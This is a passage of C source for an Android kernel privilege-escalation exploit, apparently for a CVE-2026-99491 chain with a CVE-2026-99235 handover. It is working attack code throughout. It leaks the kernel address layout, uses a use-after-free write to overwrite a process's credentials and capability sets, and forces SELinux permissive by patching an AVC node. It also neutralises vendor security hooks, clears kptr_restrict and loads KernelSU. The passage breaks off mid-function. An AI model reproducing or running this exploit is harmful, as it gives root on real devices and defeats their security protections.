                if (prctl(PR_CAP_AMBIENT, PR_CAP_AMBIENT_IS_SET, cap_bits[i],
                          0, 0) == 1)
                    out[4] |= bit;
                if (prctl(PR_CAPBSET_READ, cap_bits[i], 0, 0, 0) == 1)
                    out[3] |= bit;
            }
            (void)!write(4, out, sizeof(out));
        } else if (c == 'U') {
            /* Real/effective ids after the cred range is zeroed: ksud
             * refuses to late-load when getuid() != 0.  fsuid is included
             * because the permissive window opens the root-owned enforce
             * file through its owner bits, so the SYN zero store that sets
             * fsuid=0 must be confirmed (and retried on a miss) before the
             * state probe. */
            uint32_t ids[5];

            ids[0] = (uint32_t)getuid();
            ids[1] = (uint32_t)geteuid();
            ids[2] = (uint32_t)getgid();
            ids[3] = (uint32_t)getegid();
            ids[4] = child_fsuid();
            {
                ssize_t wn = write(4, ids, sizeof(ids));

                if (wn != (ssize_t)sizeof(ids))
                    printf("[child] U reply=%zd errno=%d\n", wn, errno);
            }
        } else if (c == 'B') {
            /* Trigger the setenforce AVC check under the kmem trace and
             * report the new avc_node address.  The enforce file is
             * opened through its owner DAC bits (fsuid 0); the write is
             * denied until the parent patches the node's flags. */
            unsigned long long node = 0;
            unsigned char *tb;
            int cpu;
            int open_ok = 0, oerr = 0;
            unsigned fsu;

            printf("[child] B enter uid=%u euid=%u\n", (unsigned)getuid(),
                   (unsigned)geteuid());
            (void)fsync(1);

            tb = malloc(TRACE_BUF_BYTES);
            cpu = sched_getcpu();
            fsu = child_fsuid();
            if (cpu < 0)
                cpu = 0;
            trace_reset();
            trace_wr(TR_PATH "/tracing_on", "1");
            {
                int ef = open("/sys/fs/selinux/enforce", O_WRONLY);

                if (ef >= 0) {
                    open_ok = 1;
                    (void)!write(ef, "0", 1);
                    close(ef);
                } else {
                    oerr = errno;
                }
            }
            trace_wr(TR_PATH "/tracing_on", "0");
            if (tb) {
                long tn = trace_read_cpu(cpu, tb, TRACE_BUF_BYTES);

                /* Without a successful open the write never reaches
                 * sel_write_enforce, so any avc allocation in the
                 * window belongs to another check and must not be
                 * patched. */
                if (open_ok && tn > 0)
                    node = trace_avc_ptr(tb, (size_t)tn, (int)getpid());
                free(tb);
            }
            printf("[child] avc trigger open=%d errno=%d fsuid=%u "
                   "node=%#llx\n", open_ok, oerr, fsu, node);
            {
                struct {
                    uint64_t node;
                    uint32_t open_ok;
                    uint32_t oerr;
                    uint32_t fsuid;
                } rb;

                rb.node = node;
                rb.open_ok = (uint32_t)open_ok;
                rb.oerr = (uint32_t)oerr;
                rb.fsuid = fsu;
                (void)!write(4, &rb, sizeof(rb));
            }
        } else if (c == 'R') {
            uint32_t enf = 0xffffffffu;
            int ef = open("/sys/fs/selinux/enforce", O_WRONLY);

            if (ef >= 0) {
                (void)!write(ef, "0", 1);
                close(ef);
            }
            enf = (uint32_t)selinux_enforce_now();
            printf("[child] avc retry enforce=%u\n", enf);
            (void)!write(4, &enf, sizeof(enf));
        }
    }
}

static int read_full(int fd, void *buf, size_t n) {
    unsigned char *p = buf;
    size_t got = 0;
    while (got < n) {
        ssize_t r = read(fd, p + got, n - got);
        if (r < 0 && errno == EINTR)
            continue;
        if (r <= 0)
            return -1;
        got += (size_t)r;
    }
    return 0;
}

/* Full set readback: eff, prm, inh, bset, ambient mask (see child 'A'). */
static int caps_all_read(int go, int st, uint64_t out[5]) {
    if (write(go, "A", 1) != 1)
        return -1;
    if (read_full(st, out, 5 * sizeof(uint64_t)) != 0)
        return -1;
    return 0;
}

/*
 * Fork a child that re-execs this binary in wait mode on `cpu`, so its
 * exec allocates a private committed cred we can leak and then patch.
 * Returns the pid; fd 3 (commands) / fd 4 (status) are handed back.
 */
static pid_t spawn_wait_child(int cpu, int *go_out, int *st_out) {
    int go[2], st[2];
    if (pipe(go) || pipe(st))
        return -1;
    pid_t p = fork();
    if (p == 0) {
        char ch;
        int g2, s2;
        cpu_set_t set;
        close(go[1]);
        close(st[0]);
        CPU_ZERO(&set);
        CPU_SET(cpu, &set);
        sched_setaffinity(0, sizeof(set), &set);
        g2 = fcntl(go[0], F_DUPFD, 20);
        s2 = fcntl(st[1], F_DUPFD, 20);
        if (g2 < 0 || s2 < 0)
            _exit(125);
        close(go[0]);
        close(st[1]);
        dup2(g2, 3);
        close(g2);
        dup2(s2, 4);
        close(s2);
        if (read(3, &ch, 1) != 1)
            _exit(126);
        execl("/proc/self/exe", "exp", "wait", (char *)NULL);
        _exit(127);
    }
    if (p < 0) {
        close(go[0]);
        close(go[1]);
        close(st[0]);
        close(st[1]);
        return -1;
    }
    close(go[0]);
    close(st[1]);
    *go_out = go[1];
    *st_out = st[0];
    return p;
}

/* --- unified KernelSU entry (handover from another privilege scheme) ----
 *
 * The 99491 chain reaches the module load from its own UAF chain.  The
 * 99235 scheme reaches the same kernel state with its tracefs hist chain and
 * then execs this binary with the `ksu` argument.  Both paths hand the load
 * to the code below: stage the installed manager's ksud, extract the KMI
 * module embedded in it, neutralise vr/hooks_defend through the profile's
 * symbols, run the official `ksud late-load` and finish with the same
 * post-load steps.  The caller has already installed root-equivalent
 * credentials and opened a permissive window; that window also lets this
 * stage clear kptr_restrict itself, since the 99235 chain never reaches the
 * 99491 store that does it. */

/* Runtime address of one kallsyms entry; turns the profile's link-time
 * constants into a KASLR slide when the caller did not supply one. */
static int ksu_kallsyms_lookup(const char *name, unsigned long long *out)
{
    FILE *f = fopen("/proc/kallsyms", "r");
    char line[256], sym[128], type;

    if (!f)
        return -1;
    while (fgets(line, sizeof line, f)) {
        unsigned long long addr;

        if (sscanf(line, "%llx %c %127s", &addr, &type, sym) != 3)
            continue;
        if (!strcmp(sym, name)) {
            fclose(f);
            if (!addr)
                return -1;
            *out = addr;
            return 0;
        }
    }
    fclose(f);
    return -1;
}

static unsigned long long ksu_slide(void)
{
    const char *env = getenv("CVE99491_SLIDE");
    unsigned long long run = 0, slide;

    if (env && *env) {
        slide = strtoull(env, NULL, 0);
        printf("[ksu] slide=%#llx (CVE99491_SLIDE)\n", slide);
        return slide;
    }
    if (cfg.selinux_state &&
        ksu_kallsyms_lookup("selinux_state", &run) == 0 &&
        run > cfg.selinux_state) {
        slide = run - cfg.selinux_state;
        printf("[ksu] slide=%#llx (kallsyms)\n", slide);
        return slide;
    }
    printf("[!] ksu: KASLR slide unknown (set CVE99491_SLIDE)\n");
    return 0;
}

/* 99235 hands over before any UAF store, so a plain sysctl write cannot
 * clear kptr_restrict: proc_sys_permission()/test_perm() only grants that
 * write to euid 0, while this stage runs as the app uid.  Reuse the 99491
 * SYN store instead, so ksud can read real addresses from kallsyms. */
static void ksu_zero_kptr(unsigned long long slide)
{
    unsigned long long kptr = SYM_KPTR_RESTRICT + slide;
    int v;

    if (!kptr) {
        printf("[ksu] kptr: no profile offset, keep relink fallback\n");
        return;
    }
    if (spray_setup() != 0) {
        printf("[ksu] kptr: spray setup failed, keep relink fallback\n");
        return;
    }
    printf("[ksu] kptr SYN store @%#llx before=%d\n", kptr,
           read_sysctl_int("/proc/sys/kernel/kptr_restrict"));
    (void)parent_kptr_zero(kptr, 512, 20);
    v = read_sysctl_int("/proc/sys/kernel/kptr_restrict");
    printf("[ksu] kptr after SYN store=%d\n", v);
    spray_release();
}

static int ksu_only_main(void)
{
    char ksud[640] = "";
    unsigned long long slide = ksu_slide();
    int rc;

    printf("KSU mode=handover profile=%s uid=%u euid=%u fsuid=%u\n",
           cfg.release, (unsigned)getuid(), (unsigned)geteuid(),
           child_fsuid());
    if (!slide) {
        printf("[-] ksu: refusing to relink modules without a slide\n");
        printf("[+] done\n");
        return 3;
    }
    ksu_zero_kptr(slide);
    if (ksu_prepare_ksud(ksud, sizeof ksud) != 0) {
        printf("[-] ksu: no manager ksud staged\n");
        enforce_on();
        printf("[+] done\n");
        return 4;
    }
    if (ksu_stage_embedded_ko(ksud) != 0)
        printf("[!] x: no embedded ko staged, late-load uses ksud only\n");
    /* Same order as the 99491 chain: drop vr's exit probe before anything
     * with the fabricated credentials is spawned, then release the vendor
     * load gate.  All three fixed-zero stages below share one spray, so the
     * sockets stay open until the last store landed; closing them after the
     * kptr stage would leave the next stage writing to closed fds. */
    {
        cpu_set_t all;
        long ncpu = sysconf(_SC_NPROCESSORS_CONF);

        if (ncpu <= 0 || ncpu > CPU_SETSIZE)
            ncpu = 8;
        CPU_ZERO(&all);
        for (long i = 0; i < ncpu; i++)
            CPU_SET(i, &all);
        (void)sched_setaffinity(0, sizeof all, &all);
    }
    if (spray_setup() != 0) {
        printf("[-] ksu: spray setup failed\n");
        enforce_on();
        printf("[+] done\n");
        return 6;
    }
    if (!vr_skip_diag() && vr_disarm(slide, 512, 20) != 0) {
        printf("[-] vr: disarm failed, aborting before the load\n");
        spray_release();
        enforce_on();
        printf("[+] done\n");
        return 8;
    }
    ksu_bsp_release(ksu_embedded_ko());
    /* The 99235 exec handover leaves the vendor module gate closed: the
     * engine hands over without clearing it, and its sysfs release above is
     * rejected for this non-root cred.  Clear it with the same fixed-zero UAF
     * store the 99491 chain uses, and refuse to continue while it stays
     * closed - a finit_module behind a live veto only yields EPERM. */
    if (cve_cfg_gate_present()) {
        int grc = gate_clear(slide, 512, 20);

        if (grc != 0) {
            printf("[-] gate: vendor module gate still closed, aborting\n");
            spray_release();
            enforce_on();
            printf("[+] done\n");
            return 7;
        }
        /* The 99491 parent re-zeroes kptr once its child reports the gate is
         * clear.  This stage is its own parent, so land the same store here
         * and cache the guard base before hdpatch, exactly as that chain
         * does after the kptr handshake. */
        (void)parent_kptr_zero(SYM_KPTR_RESTRICT + slide, 512, 20);
        printf("[kptr-handover] kptr_restrict=%d\n",
               read_sysctl_int("/proc/sys/kernel/kptr_restrict"));
        (void)ksu_capture_hd_base(slide);
    }
    spray_release();
    /* vrpatch and hdpatch only truncate an existing verdict inode: the
     * loader has no DAC_OVERRIDE over the shell-owned 0771 /data/local/tmp,
     * and the 99491 parent pre-creates both files 0666 for that reason.
     * The handover path has no such parent, so do it here before the caps
     * are trimmed. */
    {
        static const char *const verdicts[] = {
            "/data/local/tmp/vr_patch_ok",
            "/data/local/tmp/hd_patch_ok",
        };

        for (size_t i = 0; i < sizeof verdicts / sizeof verdicts[0]; i++) {
            int lf = open(verdicts[i], O_CREAT | O_WRONLY | O_TRUNC, 0666);

            if (lf >= 0) {
                (void)fchmod(lf, 0666);
                close(lf);
            } else {
                printf("[-] x: verdict %s open errno=%d\n", verdicts[i], errno);
            }
        }
    }
    /* The 99491 child reaches this load with fsuid 0: its fake cred was
     * written by the exploit, and that is what lets the official late-load
     * touch /data/adb (0700 root) while the permissive window is open.  The
     * 99235 handover starts with fsuid 0x000e0005, so lower it here as well;
     * only fsuid/fsgid change, uid/euid stay at the fabricated value so the
     * vendor guard never sees a real uid 0. */
    {
        unsigned before = child_fsuid();

        (void)setfsgid(0);
        (void)setfsuid(0);
        printf("[ksu] fsuid %u -> %u before late-load\n", before, child_fsuid());
    }
    /* The engine hands the handover every capability; the 99491 child runs
     * with CHOWN, DAC_READ_SEARCH, SYS_MODULE, SYS_CHROOT, MAC_ADMIN,
     * SYSLOG and WAKE_ALARM only, and a shell-domain process is denied when
     * it reaches for e.g. DAC_OVERRIDE.  Trim to the same seven bits so the
     * loader runs with the same credentials on both chains.  (The 99491
     * chain reports the same "Failed to switch to init mount namespace"
     * abort with this set and still ends up with a working su, so the setns
     * failure is not a capability gap to patch here.) */
    {
        struct kcap_hdr { uint32_t version; int pid; } hdr;
        struct kcap_data { uint32_t effective, permitted, inheritable; } cd[2];
        const uint32_t want[2] = { 0x00050005u, 0x0000000eu };

        hdr.version = 0x20080522u;
        hdr.pid = 0;
        if (syscall(SYS_capget, &hdr, cd) == 0) {
            printf("[ksu] worker caps eff=%08x%08x\n",
                cd[1].effective, cd[0].effective);
            for (int i = 0; i < 2; i++) {
                cd[i].effective = want[i];
                cd[i].permitted = want[i];
                /* The worker raises these bits into the ambient set before
                 * execve so ksud inherits them; PR_CAP_AMBIENT_RAISE needs
                 * the bit in permitted *and* inheritable. */
                cd[i].inheritable = want[i];
            }
            if (syscall(SYS_capset, &hdr, cd) == 0)
                printf("[ksu] worker caps trimmed to e00050005\n");
            else
                printf("[ksu] worker caps trim failed errno=%d\n", errno);
        } else {
            printf("[ksu] worker caps read failed errno=%d\n", errno);
        }
    }
    ksu_pre_load();
    ksu_arm_enforce_watchdog();
    rc = ksu_ksud_late_load(slide, ksud, 0);
    if (rc == 0)
        ksu_post_load();
    enforce_on();
    printf("KSU_DONE rc=%d\n", rc);
    printf("[+] done\n");
    return rc == 0 ? 0 : 5;
}

static void usage(const char *p) {
    fprintf(stderr,
        "usage: %s\n"
        "  CVE99491_PROFILE=/path/to/<release>.json is required and must\n"
        "  match the running kernel (uname -r).\n"
        "  Runs the full EXP chain: wacom OOB KASLR leak, kmem-trace cred\n"
        "  discovery, direct vals[] credential patch, AVC-setenforce grant\n"
        "  and the manager's ksud late-load.\n"
        "  `%s ksu` runs only that module-load stage, for a caller that\n"
        "  already installed root credentials (CVE-2026-99235 handover);\n"
        "  it also zeroes kptr_restrict with the same SYN store as the\n"
        "  99491 chain, so ksud can read /proc/kallsyms.\n",
        p, p);
}

int main(int argc, char **argv) {
    const char *profile = getenv("CVE99491_PROFILE");
    long t_start = now_ms();

    /* The handshake pipes die with the oracle child; without this a write to
     * the command pipe kills the parent with SIGPIPE (exit 141) and we lose
     * every log line after the failing command. */
    signal(SIGPIPE, SIG_IGN);
    setvbuf(stdout, NULL, _IONBF, 0);

    /* The child re-execs this binary in wait mode, so the variable has to be
     * set for every process of the run. */
    if (!profile || !*profile) {
        fprintf(stderr, "[-] CVE99491_PROFILE is not set\n");
        return 2;
    }
    if (cfg_load(profile) != 0 || cfg_verify_release() != 0)
        return 2;

    if (argc > 1 && !strcmp(argv[1], "wait"))
        return wait_child_main();

    /* Handover entry: another scheme already holds root and a permissive
     * window, so only the shared KernelSU bootstrap runs. */
    if (argc > 1 && !strcmp(argv[1], "ksu"))
        return ksu_only_main();

    printf("[*] profile=%s\n", cfg.release);

    /* A module loaded earlier stays in /proc/modules until reboot.  Running
     * the chain again would fail to load a second time, yet the liveness
     * check would still report success, so bail out explicitly. */
    if (kernel_module_live()) {
        printf("[+] kernelsu already active (skip)\n");
        return 0;
    }

    long spray_n = 512, spread_ms = 20;
    long t_root = 0;
    int cpu = 0;

    if (argc > 1) {
        usage(argv[0]);
        return 2;
    }
    printf("[*] spray=%ld spread=%ldms\n", spray_n, spread_ms);

    /* Coordination files are recreated per run; a stale go.flag would let
     * the child leave its wait loop early. */
    unlink("/data/local/tmp/go.flag");
    unlink("/data/local/tmp/ksu.cfg");
    unlink("/data/local/tmp/cve99491.ksu.out");
    /* The KSU stage runs with fsuid 0 after the credential patch and
     * cannot create files in this 0771 directory (other has x only), so
     * pre-create its log world-writable. */
    {
        int lf = open("/data/local/tmp/cve99491.ksu.out",
                      O_CREAT | O_WRONLY, 0666);

        if (lf >= 0) {
            fchmod(lf, 0666);
            close(lf);
        }
    }
    /* pstore scratch: the pstore files are 0400 root and belong to no one
     * the child can write into, so give the directory a world-writable
     * mode for the fsuid-0 child. */
    (void)mkdir("/data/local/tmp/pstore", 0777);
    (void)chmod("/data/local/tmp/pstore", 0777);
    /* vrpatch verdict: the module runs with the fake cred, which has no
     * CAP_DAC_OVERRIDE, so it cannot create files in this 0771 directory.
     * Pre-create the inode 0666 from the shell parent; the module only
     * truncates and writes it.  O_TRUNC also clears a stale verdict from an
     * earlier run. */
    {
        int lf = open("/data/local/tmp/vr_patch_ok",
                      O_CREAT | O_WRONLY | O_TRUNC, 0666);

        if (lf >= 0) {
            fchmod(lf, 0666);
            close(lf);
        }
    }
    /* Same for hdpatch's verdict file. */
    {
        int lf = open("/data/local/tmp/hd_patch_ok",
                      O_CREAT | O_WRONLY | O_TRUNC, 0666);

        if (lf >= 0) {
            fchmod(lf, 0666);
            close(lf);
        }
    }
    /* Parent->child release flag for the gated path: pre-create 0666 here
     * so the child (uid != 0, dir 0771) can only poll it, never create it.
     * Truncating now clears a stale marker from an interrupted run. */
    {
        int lf = open("/data/local/tmp/kptr.ok",
                      O_CREAT | O_WRONLY | O_TRUNC, 0666);

        if (lf >= 0) {
            fchmod(lf, 0666);
            close(lf);
        }
    }
    /* Second handshake, used after hdpatch neutralised the guard: the child
     * reports CVE_HD_DONE, the parent lands the reliable SYN zero and writes
     * this flag.  Pre-created 0666 for the same reason as kptr.ok. */
    {
        int lf = open("/data/local/tmp/hd.ok",
                      O_CREAT | O_WRONLY | O_TRUNC, 0666);

        if (lf >= 0) {
            fchmod(lf, 0666);
            close(lf);
        }
    }

    {
        cpu_set_t set;

        CPU_ZERO(&set);
        CPU_SET(cpu, &set);
        if (sched_setaffinity(0, sizeof(set), &set) != 0) {
            perror("sched_setaffinity");
            return 1;
        }
    }

    /* 1. KASLR: worker.func low/high through the wacom OOB read. */
    unsigned lo = 0, hi = 0;
    int leak_ok = 0;

    for (int a = 0; a < 4 && !leak_ok; a++) {
        if (a)
            usleep(200000);
        if (leak_word(UHID_WORKER_IDX, &lo) == 0 &&
            leak_word(UHID_WORKER_IDX + 1, &hi) == 0)
            leak_ok = 1;
    }
    if (!leak_ok) {
        fprintf(stderr, "[-] KASLR leak failed\n");
        return 1;
    }
    unsigned long long worker = ((unsigned long long)hi << 32) | lo;
    unsigned long long slide = worker - SYM_UHID_WORKER;

    printf("[+] worker.func = %#llx  slide = %#llx\n", worker, slide);
    printf("[t] kaslr t=%ld ms\n", now_ms() - t_start);

    /* 2. Trace window: the world-writable kmem/rss_stat trigger enables
     *    kmem_cache_alloc/kmalloc for the shell; the child's exec then
     *    exposes its committed cred and SELinux blob in the raw ring. */
    if (trace_prepare() != 0) {
        fprintf(stderr, "[-] trace prepare failed\n");
        return 1;
    }
    if (spray_setup() < 0)
        return 1;
    printf("[t] trace+spray ready t=%ld ms\n", now_ms() - t_start);

    /* 2b. 5.10 MKP: the TEE guard is armed before any commit_creds/AVC
     *     operation below.  Clear its android_vh_* funcs while the spray is
     *     still set up; the child and the cred oracle then run unobserved. */
    if (vr_skip_diag())
        printf("[*] vr: disarm skipped (override)\n");
    else if (mkp_disarm(slide, spray_n, spread_ms) != 0) {
        fprintf(stderr, "[-] mkp: disarm failed, aborting before cred work\n");
        return 1;
    }

    unsigned char *raw = malloc(TRACE_BUF_BYTES);

    if (!raw) {
        fprintf(stderr, "[-] trace buffer alloc failed\n");
        return 1;
    }

    /* 3. Spawn the wait child and capture its exec cred.  The first
     *    allocation of the window is the committed exec cred; a window
     *    with fewer than two cred/blob pairs never contained it. */
    unsigned long long R = 0;
    pid_t child = -1;
    int go = -1, st = -1;

    for (int i = 0; i < 96 && !R; i++) {
        int g = -1, s = -1;
        int hello_ok = 0;
        pid_t c = spawn_wait_child(cpu, &g, &s);

        if (c < 0)
            break;
        trace_reset();
        trace_wr(TR_PATH "/tracing_on", "1");
        (void)!write(g, "A", 1);
        /* The child writes CHILD_HELLO after execve completes, i.e. after
         * prepare_creds allocated and commit_creds installed the live
         * cred.  Waiting for it instead of a fixed sleep puts that
         * allocation in every trace window even under load. */
        {
            uint32_t h = 0;
            int hn = read_full(s, &h, sizeof(h));

            hello_ok = hn == 0 && h == CHILD_HELLO;
            if (!hello_ok)
                printf("[-] child %d exec handshake failed (n=%d)\n",
                       (int)c, hn);
        }
        trace_wr(TR_PATH "/tracing_on", "0");
        long n = trace_read_cpu(cpu, raw, TRACE_BUF_BYTES);

        if (n > 0) {
            (void)trace_cred_ptr(raw, n, (int)c);
            printf("[*] trace pairs=%d\n", g_npairs);
            if (hello_ok && g_npairs >= 2) {
                R = g_pair_cred[0];
                child = c;
                go = g;
                st = s;
            }
        }
    }
    free(raw);
    if (!R) {
        fprintf(stderr, "[-] no reachable child cred\n");
        return 1;
    }
    printf("[+] child %d cred = %#llx (direct vals path)\n", (int)child, R);

    /* 4. Locate the live cred with a userspace oracle: a direct vals
     *    store at cred->sgid leaves sgid = 0x000e0005 and euid = 0,
     *    which the child reports through the status pipe. */
    unsigned long long cand[12], live = 0;
    int nc = 0;

    for (int k = 0; k < g_npairs && nc < 12; k++)
        cand[nc++] = g_pair_cred[k];
    for (int k = 0; k < g_tr_npts && nc < 12; k++) {
        int dup = 0;

        for (int j = 0; j < nc; j++)
            if (cand[j] == g_tr_ptrs[k])
                dup = 1;
        if (!dup)
            cand[nc++] = g_tr_ptrs[k];
    }
    if (!nc)
        cand[nc++] = R;
    printf("[*] probing %d cred candidates (first=%#llx)\n", nc, cand[0]);
    for (int k = 0; k < nc; k++)
        printf("[*] cand[%d]=%#llx\n", k, cand[k]);
    for (int k = 0; k < nc && !live; k++) {
        /* The exec cred is the first allocation in the window; give it
         * more attempts than the aliases. */
        int tries = k == 0 ? 4 : 2;

        for (int t = 0; t < tries && !live; t++) {
            uint32_t ids[5] = { 0, 0, 0, 0, 0 };
            int wrc, alive;

            /* Probe with the final non-zero uid instead of euid=0: a
             * temporary euid 0 is what the vendor vr hook watches for,
             * and killing the child on the first oracle write leaves no
             * reply behind.  The fixed switch word at cred->uid sets
             * uid=0x000e0005, gid=0; the child reports it via 'U'. */
            alive = kill(child, 0) == 0;
            wrc = direct_uaf_write(cand[k] + CRED_UID, spray_n, spread_ms);
            printf("[*] cand %d/%d try %d ridx uid rc=%d alive=%d\n", k + 1,
                   nc, t + 1, wrc, alive);
            if (wrc < 0)
                continue;
            spray_drain();
            if (write(go, "U", 1) != 1) {
                printf("[-] oracle go write failed errno=%d\n", errno);
                break;
            }
            if (read_full(st, ids, sizeof(ids)) != 0) {
                int ws = 0;
                pid_t wr = waitpid(child, &ws, WNOHANG);

                printf("[-] oracle status read failed waitpid=%d ws=%#x\n",
                       (int)wr, ws);
                break;
            }
            printf("[*] cand %d/%d try %d uid=%u euid=%u gid=%u egid=%u "
                   "fsuid=%u\n", k + 1, nc, t + 1, ids[0], ids[1], ids[2],
                   ids[3], ids[4]);
            if (ids[0] == 0x000e0005u)
                live = cand[k];
        }
    }
    if (!live) {
        fprintf(stderr, "[-] no live cred among %d candidates\n", nc);
        return 1;
    }
    R = live;
    printf("[+] live cred %#llx via uid oracle\n", R);
    printf("[t] cred found t=%ld ms\n", now_ms() - t_start);

    /* 5. AVC grant, last step before the load: the permissive window only
     *    needs fsuid 0, and opening the root-owned 0644 enforce file
     *    through its owner DAC bits avoids any capability check, so the
     *    caps injected above are not exercised on a file-open path.  The
     *    window this opens is closed by the child right after the module
     *    load. */
    int avc_ok = 0;
    /* Bootstrap: copy the installed manager's ksud out so the shell domain
     * can exec it.  ksud late-load extracts the KMI module embedded in its
     * own binary and resolves symbols from /proc/kallsyms. */
    char ksud_path[640] = "";
    int ksu_ready = ksu_prepare_ksud(ksud_path, sizeof ksud_path) == 0;

    /* Plan X: stage the module embedded in the manager's ksud before the
     * child runs, so late-load can relink it here if ksud's kallsyms parse
     * fails (OS7 keeps restoring kptr_restrict=2). */
    if (ksu_ready && ksu_stage_embedded_ko(ksud_path) != 0)
        printf("[!] x: no embedded ko staged, late-load uses ksud only\n");

    if (ksu_ready)
        printf("[+] ksu: manager ksud ready (%s)\n", ksud_path);
    else
        printf("[-] ksu: no manager ksud\n");
    /* 6. Credentials and capabilities for the module load, injected while
     *    SELinux is still Enforcing.  These stores land in the child's live
     *    cred, and no file-open in this phase exercises a DAC capability
     *    (fsuid 0 owns the selinuxfs node, /data/local/tmp files are 0666),
     *    so the OEM "killed on injected DAC cap" hook stays quiet.  Doing
     *    this before the AVC grant leaves the permissive window covering
     *    only finit_module: this ROM's watchdog hard-resets the device when
     *    Enforcing stays 0 for more than a few seconds. */
    int caps_ok = 0;
    if (ksu_ready) {
        /* uid and euid must stay at the non-zero marker: zeroing them trips
         * the vendor guard and the child is killed before the load. */
        {
            uint32_t ids[5] = { 0, 0, 0, 0, 0 };
            int marked = 0;

            {
                for (int round = 0; round < 4 && !marked; round++) {
                    int urc;

                    printf("[*] uaf ids uid round %d\n", round + 1);
                    (void)fsync(1);
                    urc = direct_uaf_write(R + CRED_UID, spray_n, spread_ms);
                    printf("[*] uaf ids uid round %d rc=%d\n", round + 1, urc);
                    (void)fsync(1);
                    spray_drain();
                    printf("[*] uaf ids euid round %d\n", round + 1);
                    (void)fsync(1);
                    urc = direct_uaf_write(R + CRED_EUID, spray_n, spread_ms);
                    printf("[*] uaf ids euid round %d rc=%d\n", round + 1,
                           urc);
                    (void)fsync(1);
                    spray_drain();
                    if (write(go, "U", 1) != 1 ||
                        read_full(st, ids, sizeof(ids)) != 0) {
                        fprintf(stderr, "[-] id probe failed (child gone)\n");
                        goto caps_done;
                    }
                    printf("[*] ids: uid=%u euid=%u gid=%u egid=%u "
                           "fsuid=%u\n", ids[0], ids[1], ids[2], ids[3],
                           ids[4]);
                    if (ids[0] == 0x000e0005u &&
                        ids[1] == 0x000e0005u &&
                        ids[2] == 0 && ids[3] == 0)
                        marked = 1;
                }
                if (!marked)
                    fprintf(stderr, "[-] id marker incomplete; ids stay "
                            "0x000e0005\n");
            }
        }

        /* Fill every cap set so the bits survive the ksud execve()
         * (ambient path).  Compose each field from the base store plus the
         * +2 store: the base contributes bits 0,2,17,18,19 and the +2
         * store contributes 16,18,33,34,35, giving 0x0e00050005.  Bits 0
         * and 2 are needed by ksud's late-load stage scripts, so the
         * +2-only form is not sufficient.  The +2 store spills into the
         * next field's low 16 bits, so the field order below is
         * load-bearing.  A field already carrying the mask is left
         * untouched, and a missed store is retried in place instead of
         * re-sweeping the whole set. */
        const unsigned long set_off[] = {
            CRED_CAP_INHERITABLE, CRED_CAP_PERMITTED, CRED_CAP_EFFECTIVE,
            CRED_CAP_BSET, CRED_CAP_AMBIENT,
        };
        /* Child 'A' reports eff, prm, inh, bset, ambient. */
        static const int set_rep[] = { 2, 1, 0, 3, 4 };
        const unsigned nset =
            (unsigned)(sizeof(set_off) / sizeof(set_off[0]));
        const uint64_t want = 0x0000000e00050005ULL;
        int caps_dead = 0;

        for (int round = 0; round < 4 && !caps_ok && !caps_dead; round++) {
            uint64_t st4[5];
            int pass_ok = 1;

            if (caps_all_read(go, st, st4) != 0) {
                fprintf(stderr, "[-] caps read failed (child gone)\n");
                caps_dead = 1;
                break;
            }
            for (unsigned s = 0; s < nset && pass_ok; s++) {
                int field_ok = (st4[set_rep[s]] & want) == want;
                int read_ok = 1;

                if (field_ok) {
                    printf("[*] caps: field %#lx already set, skip\n",
                           (unsigned long)set_off[s]);
                    continue;
                }
                for (int t = 0; t < 3 && !field_ok && read_ok; t++) {
                    int urc;

                    printf("[*] uaf caps round %d off=%#lx%s\n", round + 1,
                           (unsigned long)set_off[s], t ? " retry" : "");
                    (void)fsync(1);
                    urc = direct_uaf_write(R + set_off[s], spray_n,
                                           spread_ms);
                    printf("[*] uaf caps round %d off=%#lx rc=%d\n",
                           round + 1, (unsigned long)set_off[s], urc);
                    (void)fsync(1);
                    spray_drain();
                    urc = direct_uaf_write(R + set_off[s] + 2, spray_n,
                                           spread_ms);
                    printf("[*] uaf caps round %d off=%#lx+2 rc=%d\n",
                           round + 1, (unsigned long)set_off[s], urc);
                    (void)fsync(1);
                    spray_drain();
                    if (caps_all_read(go, st, st4) != 0) {
                        fprintf(stderr,
                                "[-] caps read failed (child gone)\n");
                        read_ok = 0;
                        break;
                    }
                    field_ok = (st4[set_rep[s]] & want) == want;
                }
                if (!read_ok) {
                    caps_dead = 1;
                    pass_ok = 0;
                } else if (!field_ok) {
                    pass_ok = 0;
                    printf("[-] caps: field %#lx incomplete after retries\n",
                           (unsigned long)set_off[s]);
                }
            }
            if (pass_ok) {
                printf("[*] caps: eff=%#llx prm=%#llx inh=%#llx bnd=%#llx amb=%#llx\n",
                       (unsigned long long)st4[0],
                       (unsigned long long)st4[1],
                       (unsigned long long)st4[2],
                       (unsigned long long)st4[3],
                       (unsigned long long)st4[4]);
                caps_ok = 1;
            }
        }
        if (!caps_ok)
            fprintf(stderr, "[-] caps: exec-surviving set incomplete\n");
    }

    /* Optional module layout check: report where the boot-loaded modules
     * landed relative to kernel data, so an out-of-range ADRP relocation is
     * visible before the embedded-ko relink.  Stop before any further spray. */
    if (getenv("CVE99491_DIAG")) {
        static const char *const mods[] = { "mkp", "vr", "hooks_defend" };
        unsigned long long sel = SYM_SELINUX_STATE + slide;

        printf("[diag] selinux_state=%#llx\n", sel);
        for (size_t i = 0; i < sizeof mods / sizeof mods[0]; i++) {
            char path[96], buf[64];
            ssize_t n;

            snprintf(path, sizeof path, "/sys/module/%s/sections/.text",
                     mods[i]);
            n = readlink(path, buf, sizeof buf - 1);
            if (n <= 0) {
                printf("[diag] %s .text unavailable (errno=%d)\n", mods[i],
                       errno);
                continue;
            }
            buf[n] = 0;
            printf("[diag] %s .text=%s\n", mods[i], buf);
        }
        printf("[diag] done\n");
        return 0;
    }

caps_done:
    /* The SYN zero at cred->fsuid+fsgid is the last store before the state
     * probe.  Verify it through the child and retry while it is alive: a
     * miss leaves fsuid=2000, and every later setenforce open would fail.
     *
     * Optional override: set CVE99491_SKIP_FSUID or create
     * /data/local/tmp/cve99491.skipfsuid to skip the store and keep the 'U'
     * probe.  CAP bit1 (DAC_OVERRIDE) cannot be used as an alternative: the
     * fixed write word is {EV_SW, SW_MUTE_DEVICE, 0} = 05 00 0e 00 .., and
     * no byte alignment of 0x05/0x0e/0x00 ever produces 0x02. */
    {
        uint32_t ids[5] = { 0, 0, 0, 0, 0 };
        int fsuid_ok = 0;
        int skip_fsuid = getenv("CVE99491_SKIP_FSUID") != NULL ||
                         access("/data/local/tmp/cve99491.skipfsuid",
                                F_OK) == 0;

        if (skip_fsuid)
            printf("[*] fsuid store skipped (override)\n");
        for (int round = 0; round < 3 && !fsuid_ok; round++) {
            ssize_t wg;
            int we;

